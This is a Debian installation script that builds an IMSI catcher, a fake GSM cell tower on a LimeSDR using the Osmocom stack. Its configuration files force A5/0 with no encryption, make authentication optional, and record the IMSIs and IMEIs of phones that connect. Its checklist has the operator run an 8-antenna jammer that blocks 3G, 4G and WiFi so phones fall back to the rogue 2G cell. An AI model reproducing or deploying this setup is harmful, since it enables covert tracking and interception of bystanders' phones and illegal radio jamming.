#!/bin/bash
# Debian installation script for IMSI Catcher
# Hardware: LimeSDR USB + GSM 900MHz antenna
# OS: Debian 12 Bookworm
# Usage: sudo ./install_debian.sh

set -e

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

log() { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
error() { echo -e "${RED}[ERROR]${NC} $1"; exit 1; }

if [ "$EUID" -ne 0 ]; then
    error "Run as root: sudo ./install_debian.sh"
fi

if ! grep -q "Debian" /etc/os-release 2>/dev/null; then
    warn "Not Debian - script may need adjustments"
fi

log "Target: Debian 12 + LimeSDR USB + Osmocom"
echo ""

log "Updating system..."
apt update && apt upgrade -y

log "Installing dependencies..."
apt install -y \
    build-essential \
    git \
    cmake \
    pkg-config \
    libusb-1.0-0-dev \
    libfftw3-dev \
    libmbedtls-dev \
    libboost-all-dev \
    libsqlite3-dev \
    libsctp-dev \
    libgnutls28-dev \
    libgcrypt20-dev \
    libpcsclite-dev \
    libtalloc-dev \
    libortp-dev \
    libmnl-dev \
    libdbi-dev \
    libdbd-sqlite3 \
    libsofia-sip-ua-glib-dev \
    libncurses5-dev \
    python3 \
    python3-pip \
    python3-venv \
    python3-dev \
    sqlite3 \
    telnet \
    usbutils \
    wget \
    curl \
    htop \
    tmux \
    vim

log "Installing LimeSDR drivers..."

# LimeSuite
cd /opt
if [ ! -d "LimeSuite" ]; then
    git clone https://github.com/myriadrf/LimeSuite.git
fi
cd LimeSuite
git checkout stable
mkdir -p build && cd build
cmake ..
make -j$(nproc)
make install
ldconfig

# Udev rules for LimeSDR
log "Setting up udev rules..."
cat > /etc/udev/rules.d/64-limesdr.rules << 'EOF'
SUBSYSTEM=="usb", ATTR{idVendor}=="04b4", ATTR{idProduct}=="8613", MODE="0666"
SUBSYSTEM=="usb", ATTR{idVendor}=="04b4", ATTR{idProduct}=="00f1", MODE="0666"
SUBSYSTEM=="usb", ATTR{idVendor}=="0403", ATTR{idProduct}=="601f", MODE="0666"
SUBSYSTEM=="usb", ATTR{idVendor}=="1d50", ATTR{idProduct}=="6108", MODE="0666"
EOF
udevadm control --reload-rules
udevadm trigger

log "Installing Osmocom stack..."

# Add Osmocom repository
cat > /etc/apt/sources.list.d/osmocom-latest.list << EOF
deb https://downloads.osmocom.org/packages/osmocom:/latest/Debian_12/ ./
EOF

wget -q -O - https://downloads.osmocom.org/packages/osmocom:/latest/Debian_12/Release.key | apt-key add -
apt update

# Install Osmocom components
apt install -y \
    osmo-hlr \
    osmo-msc \
    osmo-mgw \
    osmo-bsc \
    osmo-bts \
    osmo-trx-lms \
    osmo-stp \
    osmo-pcu \
    osmo-ggsn \
    osmo-sgsn

log "Configuring Osmocom (A5/0 - no encryption)..."

OSMO_CFG_DIR="/etc/osmocom"
mkdir -p $OSMO_CFG_DIR

# osmo-hlr.cfg
cat > $OSMO_CFG_DIR/osmo-hlr.cfg << 'EOF'
!
! OsmoHLR Configuration - IMSI Catcher
!
hlr
 store-imei
 subscriber-create-on-demand 5 cs+ps
 database /var/lib/osmocom/hlr.db
!
ctrl
 bind 127.0.0.1
!
line vty
 bind 127.0.0.1
EOF

# osmo-msc.cfg
cat > $OSMO_CFG_DIR/osmo-msc.cfg << 'EOF'
!
! OsmoMSC Configuration - IMSI Catcher
!
msc
 ! FORCE A5/0 - NO ENCRYPTION
 encryption a5 0

 ! Accept all IMSIs
 auth-tuple-max-reuse-count 3
 auth-tuple-reuse-on-connect 1

 ! SMS handling
 sms-over-gsup

 assign-tmsi

 ! Emergency calls allowed (legal requirement)
 emergency-call route-to-msisdn 112
!
mncc-int
 default-codec tch-f
!
network
 network country code 001
 mobile network code 01
 short name "CELL"
 long name "CELL"
 encryption a5 0
 neci 1
 rrlp mode none
 mm info 1
 authentication optional
!
sms-queue
 fail-attempts 5
 fail-overall 50
!
smpp
 local-tcp-port 2775
 system-id IMSI-CATCHER
 policy closed
!
ctrl
 bind 127.0.0.1
!
line vty
 bind 127.0.0.1
EOF

# osmo-bsc.cfg
cat > $OSMO_CFG_DIR/osmo-bsc.cfg << 'EOF'
!
! OsmoBSC Configuration - IMSI Catcher
!
e1_input
 e1_line 0 driver ipa
!
network
 network country code 001
 mobile network code 01
 encryption a5 0
 neci 1
 handover 0
!
 bts 0
  type osmo-bts
  band GSM900
  cell_identity 0
  location_area_code 1
  base_station_id_code 63
  ipa unit-id 1800 0
  ! ARFCN 100 = ~945 MHz (GSM 900)
  trx 0
   rf_locked 0
   arfcn 100
   nominal power 23
   max_power_red 0
   timeslot 0
    phys_chan_config CCCH+SDCCH4
   timeslot 1
    phys_chan_config SDCCH8
   timeslot 2
    phys_chan_config TCH/F
   timeslot 3
    phys_chan_config TCH/F
   timeslot 4
    phys_chan_config TCH/F
   timeslot 5
    phys_chan_config TCH/F
   timeslot 6
    phys_chan_config TCH/F
   timeslot 7
    phys_chan_config TCH/F
!
msc 0
 allow-emergency allow
!
ctrl
 bind 127.0.0.1
!
line vty
 bind 127.0.0.1
EOF

# osmo-bts.cfg (for osmo-bts-trx with LimeSDR)
cat > $OSMO_CFG_DIR/osmo-bts.cfg << 'EOF'
!
! OsmoBTS Configuration - LimeSDR
!
phy 0
 osmotrx ip local 127.0.0.1
 osmotrx ip remote 127.0.0.1
 instance 0
!
bts 0
 band GSM900
 ipa unit-id 1800 0
 oml remote-ip 127.0.0.1
 trx 0
  phy 0 instance 0
!
line vty
 bind 127.0.0.1
EOF

# osmo-trx-lms.cfg (LimeSDR specific)
cat > $OSMO_CFG_DIR/osmo-trx-lms.cfg << 'EOF'
!
! OsmoTRX-LMS Configuration - LimeSDR USB
!
trx
 bind-ip 127.0.0.1
 remote-ip 127.0.0.1
 base-port 5700
 ! TX attenuation (adjust for desired range)
 ! Higher = less power = shorter range
 tx-atten 10
 ! LimeSDR specific
 chan 0
  rx-path LNAW
  tx-path BAND1
!
line vty
 bind 127.0.0.1
EOF

# osmo-mgw.cfg
cat > $OSMO_CFG_DIR/osmo-mgw.cfg << 'EOF'
!
! OsmoMGW Configuration
!
mgcp
 bind ip 127.0.0.1
 rtp bind-ip 127.0.0.1
 rtp port-range 16000 17000
 sdp audio-payload number 3
 sdp audio-payload name GSM/8000
!
line vty
 bind 127.0.0.1
EOF

# osmo-stp.cfg
cat > $OSMO_CFG_DIR/osmo-stp.cfg << 'EOF'
!
! OsmoSTP Configuration
!
cs7 instance 0
 asp asp-clnt-msc 2905 2905 m3ua
  remote-ip 127.0.0.1
  role asp
  sctp-role client
 asp asp-clnt-bsc 2906 2906 m3ua
  remote-ip 127.0.0.1
  role asp
  sctp-role client
!
line vty
 bind 127.0.0.1
EOF

# Create data directories
mkdir -p /var/lib/osmocom
chown -R osmocom:osmocom /var/lib/osmocom 2>/dev/null || true

log "Creating systemd services..."

# Master service to start all components in order
cat > /etc/systemd/system/imsi-catcher.service << 'EOF'
[Unit]
Description=IMSI Catcher - Full Stack
After=network.target

[Service]
Type=oneshot
RemainAfterExit=yes
ExecStart=/opt/imsi-catcher/start_stack.sh
ExecStop=/opt/imsi-catcher/stop_stack.sh

[Install]
WantedBy=multi-user.target
EOF

# Create start script
mkdir -p /opt/imsi-catcher
cat > /opt/imsi-catcher/start_stack.sh << 'EOF'
#!/bin/bash
# Start Osmocom stack in correct order

echo "[+] Starting IMSI Catcher stack..."

# 1. STP (Signaling Transfer Point)
systemctl start osmo-stp
sleep 2

# 2. HLR (Home Location Register)
systemctl start osmo-hlr
sleep 2

# 3. MGW (Media Gateway)
systemctl start osmo-mgw
sleep 1

# 4. MSC (Mobile Switching Center)
systemctl start osmo-msc
sleep 2

# 5. BSC (Base Station Controller)
systemctl start osmo-bsc
sleep 2

# 6. TRX (LimeSDR Transceiver)
systemctl start osmo-trx-lms
sleep 3

# 7. BTS (Base Transceiver Station)
systemctl start osmo-bts
sleep 2

# 8. Python API
systemctl start imsi-api

echo "[+] Stack started. Check: systemctl status imsi-catcher"
EOF
chmod +x /opt/imsi-catcher/start_stack.sh

# Create stop script
cat > /opt/imsi-catcher/stop_stack.sh << 'EOF'
#!/bin/bash
# Stop Osmocom stack in reverse order

echo "[+] Stopping IMSI Catcher stack..."

systemctl stop imsi-api 2>/dev/null
systemctl stop osmo-bts 2>/dev/null
systemctl stop osmo-trx-lms 2>/dev/null
systemctl stop osmo-bsc 2>/dev/null
systemctl stop osmo-msc 2>/dev/null
systemctl stop osmo-mgw 2>/dev/null
systemctl stop osmo-hlr 2>/dev/null
systemctl stop osmo-stp 2>/dev/null

echo "[+] Stack stopped."
EOF
chmod +x /opt/imsi-catcher/stop_stack.sh

# Python API service
cat > /etc/systemd/system/imsi-api.service << 'EOF'
[Unit]
Description=IMSI Catcher Python API
After=osmo-msc.service

[Service]
Type=simple
User=root
WorkingDirectory=/opt/imsi-catcher/app
ExecStart=/opt/imsi-catcher/venv/bin/python -m src.api.rest_api
Restart=always
RestartSec=5
Environment=FLASK_ENV=production

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload

log "Setting up Python application..."

APP_DIR="/opt/imsi-catcher/app"
mkdir -p $APP_DIR

# Create virtual environment
python3 -m venv /opt/imsi-catcher/venv
source /opt/imsi-catcher/venv/bin/activate

# Install Python dependencies
pip install --upgrade pip
pip install \
    flask \
    flask-jwt-extended \
    flask-cors \
    pyotp \
    qrcode \
    cryptography \
    requests \
    gunicorn

deactivate

log "Python app directory: $APP_DIR"
log "Copy your code to $APP_DIR"

log "Configuring firewall..."

apt install -y ufw
ufw default deny incoming
ufw default allow outgoing
ufw allow ssh
ufw allow 5000/tcp comment 'IMSI API'
# Internal Osmocom ports - localhost only, no firewall rule needed
ufw --force enable

log "Testing LimeSDR connection..."
if LimeUtil --find 2>/dev/null | grep -q "LimeSDR"; then
    log "LimeSDR detected!"
    LimeUtil --find
else
    warn "LimeSDR not detected. Connect device and run: LimeUtil --find"
fi

echo ""
echo -e "${GREEN}INSTALLATION COMPLETE${NC}"
echo ""
echo "Hardware checklist:"
echo "  [ ] LimeSDR USB connected"
echo "  [ ] GSM 900MHz antenna connected to TX/RX1"
echo "  [ ] Brouilleur 8 antennes configured (3G/4G/WiFi ON, 2G OFF)"
echo ""
echo "Copy your Python code:"
echo "  scp -r src/ root@<debian-ip>:/opt/imsi-catcher/app/"
echo ""
echo "Start IMSI Catcher:"
echo "  sudo systemctl start imsi-catcher"
echo ""
echo "Check status:"
echo "  sudo systemctl status imsi-catcher"
echo "  sudo journalctl -u osmo-bts -f"
echo ""
echo "VTY access (debug):"
echo "  telnet 127.0.0.1 4242  # HLR"
echo "  telnet 127.0.0.1 4254  # MSC"
echo "  telnet 127.0.0.1 4248  # BSC"
echo ""
echo "API access:"
echo "  curl http://localhost:5000/api/v1/status"
echo ""
echo -e "${YELLOW}IMPORTANT: Test in isolated RF environment first!${NC}"
